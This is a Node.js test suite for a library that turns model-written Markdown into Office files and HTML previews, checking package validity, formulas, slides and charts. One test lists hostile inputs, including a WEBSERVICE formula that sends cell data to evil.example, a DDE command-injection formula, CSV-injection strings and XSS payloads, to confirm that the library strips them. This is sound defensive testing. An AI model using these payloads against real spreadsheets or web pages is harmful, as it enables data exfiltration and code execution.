/* Files made from what a model writes (js/docs.js, docs-sheet.js,
   docs-files.js): the Markdown, the sums, and that Word, Excel and
   PowerPoint files are well formed. Run: node --test test/docs.test.js   */
"use strict";
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const zlib = require("node:zlib");
const D = require("../js/docs-files.js");

/* reads our own zips back: name -> text, checking every checksum */
function unzip(b) {
  const buf = Buffer.from(b), out = {};
  for (let at = 0; buf.readUInt32LE(at) === 0x04034b50;) {
    const crc = buf.readUInt32LE(at + 14), size = buf.readUInt32LE(at + 18), n = buf.readUInt16LE(at + 26), x = buf.readUInt16LE(at + 28);
    const name = buf.toString("utf8", at + 30, at + 30 + n), data = buf.subarray(at + 30 + n + x, at + 30 + n + x + size);
    if (zlib.crc32) assert.strictEqual(zlib.crc32(data), crc, name);
    out[name] = data;
    at += 30 + n + x + size;
  }
  return out;
}
/* every tag closed in order, and nothing raw that XML doesn't allow */
function wellFormed(s, name) {
  const stack = [];
  s.replace(/<\?[^>]*\?>/g, "").replace(/<(\/?)([\w:]+)((?:\s+[\w:]+="[^"<]*")*)\s*(\/?)>|<|&(?!(?:amp|lt|gt|quot);)/g, function (all, close, tag, attrs, self) {
    assert.ok(tag, name + ": stray " + JSON.stringify(all));
    if (close) assert.strictEqual(stack.pop(), tag, name);
    else if (!self) stack.push(tag);
    return "";
  });
  assert.deepStrictEqual(stack, [], name);
}
function sound(kind, md) {
  const files = unzip(D.make(kind, md, { name: "x." + kind }).data), names = Object.keys(files);
  names.filter(function (n) { return /\.(xml|rels)$/.test(n); }).forEach(function (n) { wellFormed(files[n].toString("utf8"), n); });
  /* everything a part points at is there, and every part has a type */
  names.filter(function (n) { return /\.rels$/.test(n); }).forEach(function (n) {
    const base = path.posix.dirname(path.posix.dirname(n));
    for (const m of files[n].toString("utf8").matchAll(/Target="([^"]+)"( TargetMode="External")?/g)) if (!m[2]) assert.ok(files[path.posix.normalize(path.posix.join(base, m[1]))], n + " -> " + m[1]);
  });
  const types = files["[Content_Types].xml"].toString("utf8");
  for (const m of types.matchAll(/PartName="\/([^"]+)"/g)) assert.ok(files[m[1]], "typed but missing: " + m[1]);
  return files;
}
const cells = function (md, i) { const s = D.booked(md, "x")[i || 0]; return { rows: s.cells.map(function (r) { return r.map(D.display); }), problems: s.problems, cells: s.cells }; };

const RICH = "# Trip *plan* & <costs>\nA short line\n\n## One\nText with **bold**, `a < b`, [a link](https://example.com/?a=1&b=2), H<sub>2</sub>O and $x^2 = \\frac{1}{2}$.\n\n1. first\n   - inside\n2. second\n\n- [x] done\n- [ ] not yet\n\n> [!WARNING]\n> careful\n\n```js\nif (a < b && c) { }\n```\n\n| A | B |\n|---|---:|\n| tea \\| milk | 3 |\n| Total | =SUM(above) |\n\n```chart\ntype: pie\ntitle: Parts & pieces\n| p | n |\n|---|---|\n| ก | 2 |\n| b | 3 |\n```\n\n---\n\n\\pagebreak\n\n## Two\nสวัสดี \u0000\u0007 \ud83c\udf1d \ud83c";

test("each kind of Office file is a sound package", function () {
  sound("docx", RICH);
  sound("pptx", RICH + "\n\nNotes: say hello & smile");
  sound("xlsx", RICH);
  ["", " ", "just words", "# Only a title", "| a |\n|---|", "|||\n|---|---|", "```chart\n```", "```", "- ", "[[x]] ]]>"].forEach(function (md) { ["docx", "pptx", "xlsx"].forEach(function (k) { sound(k, md); D.html(k, md, { name: "x" }); }); });
});

test("the same words give the same bytes", function () {
  ["docx", "pptx", "xlsx"].forEach(function (k) { assert.ok(Buffer.from(D.make(k, RICH).data).equals(Buffer.from(D.make(k, RICH).data)), k); });
});

test("Markdown is read the way people write it", function () {
  const words = function (s) { return D.plain(D.inline(s)); };
  assert.strictEqual(words("costs $5 and $10 _____ 2*3*4 snake_case_name"), "costs $5 and $10 _____ 2*3*4 snake_case_name");
  assert.strictEqual(words("$a^2 + b^2 = c^2$ and $\\sqrt{x+1}$ with $m$"), "a2 + b2 = c2 and √(x+1) with m");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(D.inline("a **b *c*** `d*e*`"))), [{ t: "a " }, { t: "b ", b: true }, { t: "c", b: true, i: true }, { t: " " }, { t: "d*e*", code: true }]);
  const b = D.parse("1. a\n\n   more\n2. b\n   * c\n\ntext\nsame paragraph\n");
  assert.deepStrictEqual(b.map(function (x) { return x.type; }), ["list", "p"]);
  assert.deepStrictEqual(b[0].items.map(function (i) { return [i.level, i.ordered]; }), [[0, true], [0, true], [1, false]]);
  assert.deepStrictEqual(D.parse("| a | b |\n|---|---|\n| 1 |\n| x \\| y | `p|q` | z |")[0].raw, [["a", "b", ""], ["1", "", ""], ["x | y", "`p|q`", "z"]]);
  assert.deepStrictEqual(D.csv('a,"b, c"\n"say ""hi""",2\n\n'), [["a", "b, c"], ['say "hi"', "2"]]);
});

test("numbers, money, days and phone numbers in a table", function () {
  const v = D.value;
  assert.deepStrictEqual([v("1,200").n, v("฿1,200.50").n, v("(300)").n, v("-5%").n, v("250 บาท").cur, v("$3").cur], [1200, 1200.5, -300, -0.05, "฿", "$"]);
  assert.deepStrictEqual([v("0812345678").n, v("1,20").n, v("12 Main St").n, v("1234567890123456").n, v("2026-02-31").n], [undefined, undefined, undefined, undefined, undefined]);
  assert.strictEqual(v("2569-12-24").n, v("2026-12-24").n, "Buddhist years");
  assert.strictEqual(D.display({ v: v("2026-12-24").n, fmt: "date" }), "2026-12-24");
});

test("formulas: above, the same row, whole columns", function () {
  const t = cells("| Item | Price | Qty | Cost |\n|---|---|---|---|\n| a | ฿50 | 3 | =[Price]*[Qty] |\n| b | ฿20 | 2 | =[price]*[QTY] |\n| Subtotal | | | =SUM(above) |\n| Tax | | | =D4*7% |\n| Total | | =SUM(above) | =D4+D5 |");
  assert.deepStrictEqual(t.rows.slice(1), [["a", "฿50", "3", "฿150"], ["b", "฿20", "2", "฿40"], ["Subtotal", "", "", "฿190"], ["Tax", "", "", "฿13.30"], ["Total", "", "5", "฿203.30"]]);
  assert.deepStrictEqual(t.problems, []);
  /* the months of one row, not three whole columns */
  assert.deepStrictEqual(cells("| M | Jan | Feb | All | Part |\n|---|---|---|---|---|\n| a | 1 | 2 | =SUM([Jan],[Feb]) | =[Jan]/SUM([Jan]) |\n| b | 3 | 4 | =SUM([Jan]:[Feb]) | =[Jan]/SUM([Jan]) |").rows.slice(1), [["a", "1", "2", "3", "0.25"], ["b", "3", "4", "7", "0.75"]]);
  assert.deepStrictEqual(cells('| n | s | r |\n|---|---|---|\n| a | 82 | =IF([s]>=80,"A","B") |\n| b | 60 | =IF([s]>=80,"A","B") |\n| avg | =AVERAGE(above) | =COUNTIF(C2:C3,"A") |').rows[3], ["avg", "71", "1"]);
});

test("a formula that can't be right is named, not hidden", function () {
  const bad = function (f) { return cells("| a | b |\n|---|---|\n| x | 2 |\n| y | " + f + " |").problems; };
  assert.match(bad("=B2/0")[0], /B3.*zero/);
  assert.match(bad("=A2*2")[0], /words/);
  assert.match(bad("=[Nope]*2")[0], /no column called/);
  assert.match(bad("=B3+1")[0], /circle/);
  assert.match(bad("=SUM(B2")[0], /bracket/);
  assert.match(bad("=B9")[0], /empty cell/);
  assert.deepStrictEqual(bad("=XIRR(B2:B2,A2:A2)"), [], "Excel knows it, this calculator doesn't: no false alarm");
});

test("nothing in a file reaches out of it or runs", function () {
  ['=WEBSERVICE("https://evil.example/?"&A2)', '=HYPERLINK("https://evil.example","ok")', "=cmd|' /C calc'!A0", "='[other.xlsx]S'!A1", '=INDIRECT("B2")', '=IMPORTXML("http://x","y")', "=DDE(1)"].forEach(function (f) {
    const files = sound("xlsx", "| a | b |\n|---|---|\n| x | 2 |\n| y | " + f.replace(/\|/g, "\\|") + " |"), sheet = files["xl/worksheets/sheet1.xml"].toString("utf8");
    assert.doesNotMatch(sheet, /<f>/, f);
  });
  assert.strictEqual(D.safeCsv('a,b\n1,"=HYPERLINK(""http://x"",""y"")"\n@x,=1+1'), 'a,b\n1,"\'=HYPERLINK(""http://x"",""y"")"\n\'@x,=1+1');
  assert.strictEqual(D.safeCsv("a,b\n1,=A2*2\n"), "a,b\n1,=A2*2\n", "ordinary formulas stay");
  const evil = '# <script>alert(1)</script>\n[x](javascript:alert(1)) <img src=x onerror=alert(1)> [y](https://a.example/"onclick="z)\n\n| <b>a</b> |\n|---|\n| <iframe src=//e> |';
  ["docx", "pptx", "xlsx"].forEach(function (k) {
    const h = D.html(k, evil, { name: '"><script>' });
    assert.doesNotMatch(h, /<script|<img|<iframe|href="javascript|onclick="z/i, k);
    assert.match(h, /default-src 'none'/);
  });
  const doc = sound("docx", evil);
  assert.doesNotMatch(doc["word/_rels/document.xml.rels"].toString("utf8"), /javascript/);
});

test("slides: layouts by what is on them, and long ones go on", function () {
  const deck = function (md) { return D.deck(md, "x"); };
  const s = deck("# Big idea\nby us\n\n## Slide 2: Why\n- **Fast:** yes\n- **Cheap:** too\n\nNotes: smile\n\n## Numbers\n- **45%** more\n- **12** fewer\n\n## Message\nOne thing to remember.");
  assert.deepStrictEqual(s.map(function (x) { return [x.layout, x.title]; }), [["title", "Big idea"], ["content", "Why"], ["content", "Numbers"], ["content", "Message"]]);
  assert.deepStrictEqual(s[1].notes, ["smile"]);
  assert.strictEqual(s[1].shapes.filter(function (q) { return q.k === "rect"; }).length, 2);
  const long = deck("## Many\n" + Array.from({ length: 40 }, function (_, i) { return "- point number " + i + " that is long enough to take a good part of the line on this slide"; }).join("\n"));
  assert.ok(long.length >= 2 && long.length <= 6, String(long.length));
  const all = long.reduce(function (n, p) { return n + p.shapes.slice(1).reduce(function (k, q) { return k + q.paras.length; }, 0); }, 0);
  assert.strictEqual(all, 40, "no point is lost");
  const rows = deck("## T\n| a | b |\n|---|---|\n" + Array.from({ length: 45 }, function (_, i) { return "| r" + i + " | " + i + " |"; }).join("\n"));
  assert.strictEqual(rows.reduce(function (n, p) { return n + p.shapes.find(function (q) { return q.k === "table"; }).rows.length - 1; }, 0), 45);
  /* everything stays on the slide */
  s.concat(long, rows).forEach(function (p) { p.shapes.forEach(function (q) { assert.ok(q.x >= 0 && q.y >= 0 && q.x + q.w <= 13.34 && q.y + q.h <= 7.5, p.title + " " + q.k); }); });
});

test("a chart keeps to its numbers", function () {
  const c = D.parse("```chart\ntype: line\ntitle: T\nMonth,A,B\nJan,1,\nFeb,2.5,3\n```")[0];
  assert.deepStrictEqual([c.kind, c.labels, c.series.map(function (s) { return s.values; })], ["line", ["Jan", "Feb"], [[1, 2.5], [null, 3]]]);
  assert.strictEqual(D.parse("```chart\ntype: pie\n|a|b|\n|---|---|\n" + "|x|1|\n".repeat(9) + "```")[0].kind, "hbar", "nine slices read better as bars");
  const x = sound("xlsx", "| Item | Cost |\n|---|---|\n| a | 1 |\n| b | 2 |\n| Total | =SUM(above) |\n\n```chart\ntype: bar\ncolumns: Item, Cost\n```");
  assert.match(x["xl/charts/chart1.xml"].toString("utf8"), /'?x?'?!\$B\$2:\$B\$3</, "the total isn't a bar");
});

test("a column writes its numbers one way", function () {
  const h = D.html("xlsx", "| Item | Price | Year |\n|---|---|---|\n| A | 14000 | 2026 |\n| B | 3000 | 2027 |\n| Sum | =SUM(above) | |", { name: "a.xlsx" });
  assert.ok(/>3,000</.test(h) && />17,000</.test(h) && />2026</.test(h), h.slice(-900));
});

test("the iPhone app carries the same files", function (t) {
  const dir = path.join(__dirname, "../ios-bot/LuminaBot/Resources");
  const files = ["docs.js", "docs-style.js", "docs-sheet.js", "docs-files.js", "bot-files.js"];
  /* .txt, or Xcode would try to compile them. After a change: cp js/<name>.js to ios-bot/LuminaBot/Resources/<name>.js.txt */
  files.forEach(function (f) { assert.strictEqual(fs.readFileSync(path.join(dir, f + ".txt"), "utf8"), fs.readFileSync(path.join(__dirname, "../js", f), "utf8"), f); });
  /* and they run with nothing but the language itself, set up as DocsJS.swift does */
  const swift = fs.readFileSync(path.join(dir, "../Core/DocsJS.swift"), "utf8").replace(/\r/g, ""), part = function (n) { return new RegExp("static let " + n + ' = """\n([\\s\\S]*?)\n\\s*"""').exec(swift)[1].replace(/\\\\/g, "\\"); };
  const c = require("vm").createContext({}), run = function (s) { return require("vm").runInContext(s, c); };
  run(part("setup"));
  files.forEach(function (f) { run(fs.readFileSync(path.join(dir, f + ".txt"), "utf8")); });
  c.readFont = function (f) { return fs.readFileSync(path.join(dir, "DocFonts", f)).toString("base64"); };
  run(part("calls"));
  assert.match(run('lumina.make("งบ.xlsx", "| ก | ข |\\n|---|---|\\n| 1 | =[ก]*2 |")'), /"kind":"xlsx".*"rows":1/);
  assert.strictEqual(run('lumina.meta("docx", \'{"words":2}\')'), "Word · 2 words");
  assert.ok(run('lumina.bytes("docx", "# แผน", "a.docx").length') > 1000);
  assert.ok(run('lumina.wanted("ขอไฟล์ PDF หน่อย")') === "yes" && run('lumina.wanted("how was your day")') === "");
});
